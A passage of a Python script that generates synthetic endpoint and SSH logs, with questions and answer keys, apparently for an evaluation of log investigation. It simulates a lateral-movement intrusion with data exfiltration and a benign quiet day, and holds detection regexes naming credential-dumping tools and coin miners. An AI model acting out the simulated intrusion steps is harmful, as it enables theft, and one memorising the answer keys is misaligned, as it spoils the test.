        log.connect(at(13, m, 34 + log.rng.random() * 20), recv, labels, first, drop, 443, tool)
    log.process(at(13, 9, 12.3), recv, labels, S32 + "net.exe", "net.exe view /domain:TIDEWAY", first, (h, "net"), tool)
    # two PCs, then the file server: copy over the admin share, start through WMI
    for dst, t in ((acct, at(13, 31, 5.3)), (plan, at(13, 44, 27.8)), (srv, at(14, 6, 50.6))):
        there_key = (dst.name, "wsmgr")
        log.connect(t, recv, labels, first, dst.ip, 445, tool)
        log.file(t + secs(1.4), dst, SYSTEM, "System", there, (dst.name, "system"))
        log.connect(t + secs(6.1), recv, labels, first, dst.ip, 135, tool)
        log.process(t + secs(7.3), dst, labels, there, f"{there} -q", WMI, there_key, (dst.name, "wmi"))
        log.dll(t + secs(7.7), dst, labels, there, S32 + "winhttp.dll", there_key)
        log.process(t + secs(31), dst, labels, CMD, "cmd.exe /c dir /s /b " + (r"D:\Shares" if dst is srv else r"C:\Users"),
                    there, (dst.name, "dir"), there_key)
    # the wiki server refuses the account
    for s in (2.2, 9.8, 18.1):
        log.connect(at(14, 21, s), recv, labels, first, wiki.ip, 22, tool)
        port = source_port(log)
        log.sshd(at(14, 21, s + 0.7), wiki, f"Invalid user svc_labels from {recv.ip} port {port}")
        log.sshd(at(14, 21, s + 2), wiki, f"Failed password for invalid user svc_labels from {recv.ip} port {port} ssh2")
        log.sshd(at(14, 21, s + 2.2), wiki, f"Connection closed by {recv.ip} port {port} [preauth]")
    # TW-SRV-FS: the contracts share leaves
    pack, there_key = r"C:\Windows\Temp\c1.7z", (srv.name, "wsmgr")
    log.process(at(14, 52, 13.9), srv, labels, zip7, rf'"{zip7}" a {pack} D:\Shares\Contracts', there, (srv.name, "7z"),
                there_key)
    log.file(at(14, 52, 14.4), srv, labels, zip7, pack, (srv.name, "7z"))
    for k in range(7):
        log.connect(at(14, 58, 3 + k * 41 + log.rng.random() * 9), srv, labels, there, drop, 443, there_key)
    log.process(at(15, 6, 22.5), srv, labels, CMD, f"cmd.exe /c del {pack}", there, (srv.name, "del"), there_key)

    rows = log.rows()
    ran_on = lambda d: part(rows, [d.name], f"Computer={d.name} ", "Image=" + there)  # noqa: E731
    parts = {
        "entry": Part(lines_where(rows, lambda r: "EventID=1 " in r and "ParentImage=" + printer in r and render not in r),
                      ["whoami", "wsmgr.exe"]),
        "pc_to_pc": Part(lines_where(rows, lambda r: "EventID=3 " in r and f"Image={first} " in r
                                     and any(f"DestinationIp={d.ip} " in r for d in (acct, plan))),
                         [recv.name, recv.ip, acct.ip, plan.ip]),
        # the goal gives the address, so the sshd action alone also answers it
        "wiki_refused": part(rows, ["svc_labels", wiki.name, "failed_password", "invalid_user"],
                             f"svc_labels from {recv.ip} "),
        "on_acct": ran_on(acct), "on_plan": ran_on(plan), "on_server": ran_on(srv),
        "archive": part(rows, ["c1.7z"], "c1.7z", f"Computer={srv.name} ", f"Image={zip7} "),
        "upload": part(rows, [drop], "EventID=3 ", f"Computer={srv.name} ", f"DestinationIp={drop} "),
    }
    goals = [
        Goal("lat-service", "value", "Has labelprint.exe been starting anything other than its own label renderer?",
             "Yes, on TW-RECV-01 as svc_labels: cmd.exe (whoami, hostname, ipconfig) at 13:02, a PowerShell download of "
             f"wsmgr.exe from {drop} at 13:03, and wsmgr.exe itself at 13:04.", ["entry"], value="labelprint.exe"),
        Goal("lat-wiki", "value", f"Did {recv.ip} try to sign in on the Linux box, and did it work?",
             "It tried three times at 14:21 as svc_labels, an account tw-wiki does not have. All three were refused.",
             ["wiki_refused"], value=recv.ip),
        Goal("lat-pc-to-pc", "open",
             "Normally PCs here only talk to servers. Is one of them reaching directly into other PCs?",
             "Yes: TW-RECV-01 (192.168.40.21), with wsmgr.exe, connected to TW-ACCT-03 (192.168.40.33) at 13:31 and "
             "TW-PLAN-05 (192.168.40.45) at 13:44, on ports 445 and 135.", ["pc_to_pc"]),
        Goal("lat-data", "open", "Were company documents bundled up and carried off this afternoon?",
             "Very likely: on TW-SRV-FS svc_labels packed D:\\Shares\\Contracts into C:\\Windows\\Temp\\c1.7z at 14:52, "
             f"and from 14:58 to 15:02 wsmgr.exe there connected to {drop}:443 seven times. The archive was deleted at "
             "15:06.",
             ["archive", "upload"]),
        Goal("lat-reach", "cross",
             "Apart from the PC in receiving, on which machines did the intruder manage to run their program?",
             "On three, each time wsmgr.exe started through WMI as svc_labels: TW-ACCT-03 at 13:31, TW-PLAN-05 at 13:44 "
             "and the file server TW-SRV-FS at 14:06.", ["on_acct", "on_plan", "on_server"]),
        Goal("lat-dumping", "none",
             "Do we have to assume passwords were pulled out of memory? Look for any credential dumping tool.",
             "The log shows none: no known dumping tool ran, and no memory dump was written.",
             absent=[r"mimikatz|mimidrv|mimilib|sekurlsa|lsass|procdump|comsvcs|minidump|nanodump|pypykatz|lazagne|rubeus|"
                     r"kerberoast|secretsdump|pwdump|fgdump|gsecdump|wce\.exe|ntdsutil|ntds\.dit|safetykatz|dumpert",
                     r"\.dmp\b|\breg(\.exe)? +save|hklm\\sam|taskmgr|samlib|vaultcli|vaultcmd|cmdkey"],
             about=["credential", "dump", "lsass", "mimikatz", "sekurlsa", "comsvcs", "passwords", "memory"]),
    ]
    story = ("The label-printing service on TW-RECV-01 is made to run commands and to fetch wsmgr.exe. As svc_labels "
             "the intruder starts it on TW-ACCT-03, TW-PLAN-05 and the file server TW-SRV-FS, is refused by tw-wiki, "
             "and sends an archive of the contracts share to 198.51.100.201.")
    return Scenario("lateral", story, span_of(t0, t1), rows, parts, goals)


def quiet_day(seed: int = 4404) -> Scenario:
    log = DayLog(seed, datetime(2026, 12, 10))
    at = log.at
    t0, t1 = at(7, 0), at(11, 30)
    store, web = Host("ald-store", "10.91.2.5"), Host("ald-web", "10.91.2.8")
    srv = Host("ALD-SRV-1", "10.91.2.20")
    wren = Desk("ALD-FRONT-1", "10.91.6.31", r"ALDER\c.wren")
    osei = Desk("ALD-ADMIN-2", "10.91.6.40", r"ALDER\d.osei")
    vault, backup_user = "203.0.113.90", r"ALDER\svc_backup"
    site = Site("10.91.0.2", srv.ip, ("198.51.100.5", "198.51.100.8", "203.0.113.200", "203.0.113.207", "192.0.2.99"),
                PF + r"Vivaldi\Application\update_notifier.exe", "--launch-if-enabled")
    vivaldi = App(PF + r"Vivaldi\Application\vivaldi.exe", ("vivaldi_elf.dll", "vivaldi.dll"), net=("web",),
                  writes=(r"{home}\Downloads\loan-form-{n}.pdf", r"{home}\Downloads\poster-{n}.png"),
                  child="--type=gpu-process", busy=44)
    mail = App(PF + r"eM Client\MailClient.exe", ("sqlite3.dll",), net=("10.91.0.7:993", "10.91.0.7:587"),
               writes=(r"{home}\Documents\Mail\visit-{n}.ics",), busy=18)
    tickets = App(PF + r"Alder\TicketDesk\ticketdesk.exe", ("!tdprint.dll",), ("--counter 1",), ("10.91.2.8:443",),
                  (r"C:\ProgramData\TicketDesk\day-{n}.log",), busy=30)
    notepad = App(PF + r"Notepad++\notepad++.exe", ("SciLexer.dll",), (r'"{home}\Documents\notes-{n}.txt"',),
                  writes=(r"{home}\Documents\notes-{n}.txt", r"{home}\Documents\rota-{n}.csv"), starts=4, busy=3)
    desktop(log, wren, site, (vivaldi, mail, tickets), t0, t1)
    desktop(log, osei, site, (vivaldi, mail, notepad), t0, t1)
    background(log, srv, site, t0, t1)

    # the daily off-site backup on ALD-SRV-1
    nv, key = PF + r"NorthVault\nvbackup.exe", (srv.name, "nvbackup")
    log.process(at(7, 30, 0.8), srv, backup_user, nv, f'"{nv}" run --job offsite-daily --to {vault}:443', SVCHOST, key,
                (srv.name, "schedule"))
    for j, dll in enumerate((PF + r"NorthVault\nvcrypt.dll", S32 + "vssapi.dll")):
        log.dll(at(7, 30, 1.2 + j), srv, backup_user, nv, dll, key)
    for k in range(72):
        t = at(7, 31, k * 65 + log.rng.random() * 40)
        log.connect(t, srv, backup_user, nv, vault, 443, key)
        if k % 6 == 0:
            log.file(t - secs(5), srv, backup_user, nv, rf"E:\NorthVault\staging\offsite-{k // 6:02}.nvb", key)

    # d.osei's admin work
    shell = (osei.name, "shell")
    log.process(at(7, 41, 12.6), osei, osei.user, POWERSHELL, "powershell.exe", EXPLORER, shell, (osei.name, "explorer"))
    for t, script in ((at(7, 44, 3.1), "Check-Disk.ps1"), (at(8, 20, 45.9), "Get-PatchLevel.ps1 -All"),
                      (at(10, 26, 31.4), "Check-Disk.ps1")):
        key = (osei.name, "script", t)
        log.process(t, osei, osei.user, POWERSHELL, rf"powershell.exe -File \\ald-srv-1\it$\{script}", POWERSHELL, key,
                    shell)
        log.connect(t + secs(0.9), osei, osei.user, POWERSHELL, srv.ip, 445, key)
        log.file(t + secs(14), osei, osei.user, POWERSHELL, rf"{osei.home}\Reports\{t:%H%M}.csv", key)
    for host, t, mins in ((web, at(7, 52, 20.4), 21), (store, at(8, 53, 2.7), 11), (web, at(10, 8, 15.5), 33),
                          (store, at(10, 47, 9.2), 12)):
        ssh_from(log, osei, host, "dosei", t, mins)
    port = ssh_dial(log, osei, web, "dosei-adm", at(9, 18, 30.2))  # this account has a password, mistyped once
    log.sshd(at(9, 18, 39), web, f"Failed password for dosei-adm from {osei.ip} port {port} ssh2")
    session(log, web, "dosei-adm", osei.ip, at(9, 18, 46), 14, "password", port)
    job_logins(log, web, "sitepush", store.ip, t0, t1, 30)
    job_logins(log, store, "snapshots", web.ip, t0, t1, 20)
    job_logins(log, store, "scanroom", "10.91.6.52", t0, t1, 35)

    # c.wren's expired password on ald-store: refused, reset by d.osei at 08:53, then fine
    scp, key = PF + r"WinSCP\WinSCP.exe", (wren.name, "winscp")
    log.process(at(8, 37, 48.5), wren, wren.user, scp, f'"{scp}" sftp://cwren@ald-store/', EXPLORER, key,
                (wren.name, "explorer"))
    log.dll(at(8, 37, 48.9), wren, wren.user, scp, S32 + "cryptsp.dll", key)
    for t, tries in ((at(8, 38, 2.1), 3), (at(8, 40, 31.6), 2), (at(9, 6, 12.3), 0)):
        log.connect(t, wren, wren.user, scp, store.ip, 22, key)
        port = source_port(log)
        for k in range(tries):
            log.sshd(t + secs(4 + 11 * k), store, f"Failed password for cwren from {wren.ip} port {port} ssh2")
        if tries:
            log.sshd(t + secs(tries * 11 + 2), store, f"Connection closed by {wren.ip} port {port} [preauth]")
        else:
            session(log, store, "cwren", wren.ip, t + secs(5), 38, "password", port)

    # IT's deployment agent installs ColorProof on ALD-FRONT-1
    agent, app = PF + r"Alder\Deploy\deployagent.exe", PF + "ColorProof\\"
    key = (wren.name, "msiexec")
    log.process(at(9, 31, 20.3), wren, SYSTEM, MSIEXEC, r"msiexec.exe /i \\ald-srv-1\deploy$\ColorProof-4.2.msi /qn", agent,
                key, (wren.name, "deployagent"))
    log.dll(at(9, 31, 20.9), wren, SYSTEM, MSIEXEC, S32 + "msi.dll", key)
    for j, name in enumerate(("ColorProof.exe", "cpengine.dll", "profiles.dat")):
        log.file(at(9, 31, 33.5 + 2 * j), wren, SYSTEM, MSIEXEC, app + name, key)
    use(log, wren, site, App(app + "ColorProof.exe", ("cpengine.dll",), writes=(r"{home}\Pictures\proof-{n}.tif",), busy=6),
        at(10, 4, 11.2), t1, 0)

    rows = log.rows()
    parts = {
        "backup_job": part(rows, ["nvbackup", "offsite-daily"], "EventID=1 ", "--job offsite-daily"),
        "backup_traffic": part(rows, [srv.name, "nvbackup", "svc_backup"], "EventID=3 ", f"DestinationIp={vault} "),
        "install": part(rows, ["ColorProof"], f"Image={MSIEXEC} ", "ColorProof"),
        "refused": part(rows, ["cwren", wren.ip], " ald-store sshd", "Failed password"),
        "winscp": Part(lines_where(rows, lambda r: f"Image={scp} " in r and ("@ald-store" in r or f"={store.ip} " in r)),
                       ["WinSCP"]),
    }
    goals = [
        Goal("quiet-backup", "value",
             f"A lot of traffic went to {vault} early today. What is sending it, and is there a reason?",
             "nvbackup.exe on ALD-SRV-1, run by svc_backup: the scheduled off-site backup (job offsite-daily, started "
             "07:30), whose command line names that address. It made 72 connections on port 443 until about 08:48; "
             "nothing points to misuse.",
             ["backup_job", "backup_traffic"], value=vault),
        Goal("quiet-new-program", "open", "Was a new program installed on any PC this morning, and if so by whom?",
             "Yes: ColorProof 4.2 on ALD-FRONT-1 at 09:31, installed by msiexec.exe as SYSTEM from the deploy share, "
             "started by IT's deployment agent (deployagent.exe). An ordinary roll-out.", ["install"]),
        Goal("quiet-refused", "cross",
             "The storage server turned somebody away several times. At which PC were they, using what program?",
             "c.wren at ALD-FRONT-1 (10.91.6.31), with WinSCP.exe: cwren's password was refused five times between "
             "08:38 and 08:41. She got in at 09:06, so it was a password problem and not an attack.", ["refused", "winscp"]),
        Goal("quiet-address", "none",
             "A partner warns that 192.0.2.150 is spreading malware. Have any of our machines been in contact?",
             "No: 192.0.2.150 does not appear anywhere.", value="192.0.2.150", absent=[r"192\.0\.2\.15\d"],
             about=["192.0.2.150"]),
        Goal("quiet-file", "none",
             "Two museums got a file called exhibit_invoice.scr by mail. Is it on one of our PCs, or did it run?",
             "No: exhibit_invoice.scr was neither written nor started on any PC, and nor was any other .scr file.",
             value="exhibit_invoice.scr", absent=[r"invoice", r"\.scr\b"], about=["exhibit_invoice", ".scr"]),
        Goal("quiet-miner", "none",
             "The line was slow this morning. Was someone sharing torrents or mining coins on our machines?",
             "No: no torrent client or coin miner ran and nothing connected to the ports they use. The heavy traffic is "
             "the backup.",
             absent=[r"torrent|deluge|transmission|vuze|tixati|emule|\bminer|xmrig|stratum|nicehash|ethminer|cgminer|monero|"
                     r"bitcoin|phoenixminer|nbminer|t-rex",
                     r"DestinationPort=(3333|4444|5555|7777|14444|9999|8333|688\d|6969|51413|4662)\b"],
             about=["torrent", "miner", "mining", "coin", "xmrig", "monero", "nicehash", "stratum", "peer-to-peer", "p2p",
                    "file sharing", "file-sharing", "3333", "6881"]),
    ]
    story = ("Nothing bad happens. The daily off-site backup sends a lot to 203.0.113.90, WinSCP on c.wren's PC is "
             "refused by ald-store until her expired password is reset, IT's agent installs ColorProof on her PC, and "
             "d.osei runs scripts and mistypes a password once.")
    return Scenario("quiet_day", story, span_of(t0, t1), rows, parts, goals)


SCENARIOS = (stolen_key, bad_installer, lateral, quiet_day)


def main(argv: list[str] | None = None) -> int:
    ap = argparse.ArgumentParser(description=__doc__.split("\n\n")[0])
    ap.add_argument("--out", type=Path, default=Path("data/eval"))
    args = ap.parse_args(argv)
    built = [make() for make in SCENARIOS]
    if bad := problems(built):
        print("\n".join(bad))
        return 1
    for sc in built:
        write(args.out, sc)
        print(f"wrote {len(sc.rows)} lines and {len(sc.goals)} goals to {args.out / sc.name}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
